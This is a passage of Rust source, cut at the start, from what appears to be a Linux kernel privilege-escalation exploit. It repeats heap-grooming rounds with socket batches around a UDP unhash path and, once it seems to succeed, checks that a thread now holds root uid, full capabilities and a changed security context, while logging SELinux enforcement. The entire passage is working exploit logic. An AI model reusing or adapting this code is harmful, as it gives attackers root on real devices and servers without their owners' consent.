                                sh.root_setres_rg.load(Ordering::Relaxed), sh.root_setres_errg.load(Ordering::Relaxed),
                                sh.root_setres_ru.load(Ordering::Relaxed), sh.root_setres_erru.load(Ordering::Relaxed),
                                sh.root_uid_after.load(Ordering::Relaxed), sh.root_euid_after.load(Ordering::Relaxed),
                                sh.root_gid_after.load(Ordering::Relaxed), sh.root_egid_after.load(Ordering::Relaxed),
                                sh.root_exec_ret.load(Ordering::Relaxed), sh.root_exec_errno.load(Ordering::Relaxed),
                                read_enforce(), rd_boot_id() == boot_id, elapsed_ms(start_cyc));
                            let rtid = sh.root_tid.load(Ordering::Relaxed);
                            let status_path = format!("/proc/self/task/{}/status", rtid);
                            match std::fs::read_to_string(&status_path) {
                                Ok(stext) => {
                                    let mut printed = 0usize;
                                    for line in stext.lines() {
                                        if line.starts_with("Name:")
                                            || line.starts_with("Uid:")
                                            || line.starts_with("Gid:")
                                            || line.starts_with("CapInh:")
                                            || line.starts_with("CapPrm:")
                                            || line.starts_with("CapEff:")
                                            || line.starts_with("CapBnd:")
                                            || line.starts_with("CapAmb:")
                                            || line.starts_with("NoNewPrivs:")
                                            || line.starts_with("Seccomp:")
                                        {
                                            println!("ROOT_THREAD_STATUS {}", line);
                                            printed += 1;
                                        }
                                    }
                                    println!("ROOT_THREAD_STATUS_READ path={} bytes={} printed={}", status_path, stext.len(), printed);
                                }
                                Err(e) => {
                                    println!("ROOT_THREAD_STATUS_READ_ERR path={} errno={} err={:?}", status_path, e.raw_os_error().unwrap_or(0), e);
                                }
                            }
                            let ctx_path = format!("/proc/self/task/{}/attr/current", rtid);
                            match std::fs::read_to_string(&ctx_path) {
                                Ok(ctext) => {
                                    println!("ROOT_THREAD_CONTEXT path={} value={}", ctx_path, ctext.trim_end_matches(|c: char| c == '\0' || c == '\n' || c == '\r'));
                                }
                                Err(e) => {
                                    println!("ROOT_THREAD_CONTEXT_ERR path={} errno={} err={:?}", ctx_path, e.raw_os_error().unwrap_or(0), e);
                                }
                            }
                            break 'rounds;
                        } else {
                            // The page saw only receive-path writes (or no
                            // writes); udp_lib_unhash did not run. Safe to
                            // retry with a fresh final template and a reset
                            // secondary hslot before the next send.
                            println!("STAGE2_FINAL_CANDIDATE att={} t={} slot={} map={} cb70=0 cb20={} enforce={} mism={} elapsed_ms={} (unlink did not run; retrying final)",
                                att, t, hit_slot, map_name, cb20, read_enforce(), mismatches.len(), elapsed_ms(start_cyc));
                            t += 1;
                            continue;
                        }
                    } else {
                        break 'rounds;
                    }
                }
            }

            t += 1;
        }

        // Close kept sockets not consumed in this round before any re-groom.
        for i in 0..n {
            if i % SLAB_OBJS == 0 && batch[i] >= 0 {
                unsafe { close(batch[i]); }
                batch[i] = -1;
            }
        }
        println!("ROUND_DONE round={} round_att={} attempts_done={} att_global={} elapsed_ms={}",
            round, round_att, attempts_done, att_global, elapsed_ms(start_cyc));
    }

    println!("RECLAIM done attempts={} total_mismatch_attempts={} bind_errs={} attach_errs={} uring_errs={} held={} enforce_after={} now_ns={} elapsed_ms={} rounds_done={}",
        attempts_done, total_mismatch_attempts, bind_errs, attach_errs, uring_errs, held.len(), read_enforce(), now_ns(), elapsed_ms(start_cyc), rounds_done);

    sh.stop.store(true, Ordering::Relaxed);
    sh.epoch.fetch_add(1, Ordering::Release);
    for h in handles {
        let _ = h.join();
    }
    unsafe {
        if keep >= 0 { close(keep); }
        close(send_sock);
    }
    let _ = mem::size_of::<CqOffsets>();
}
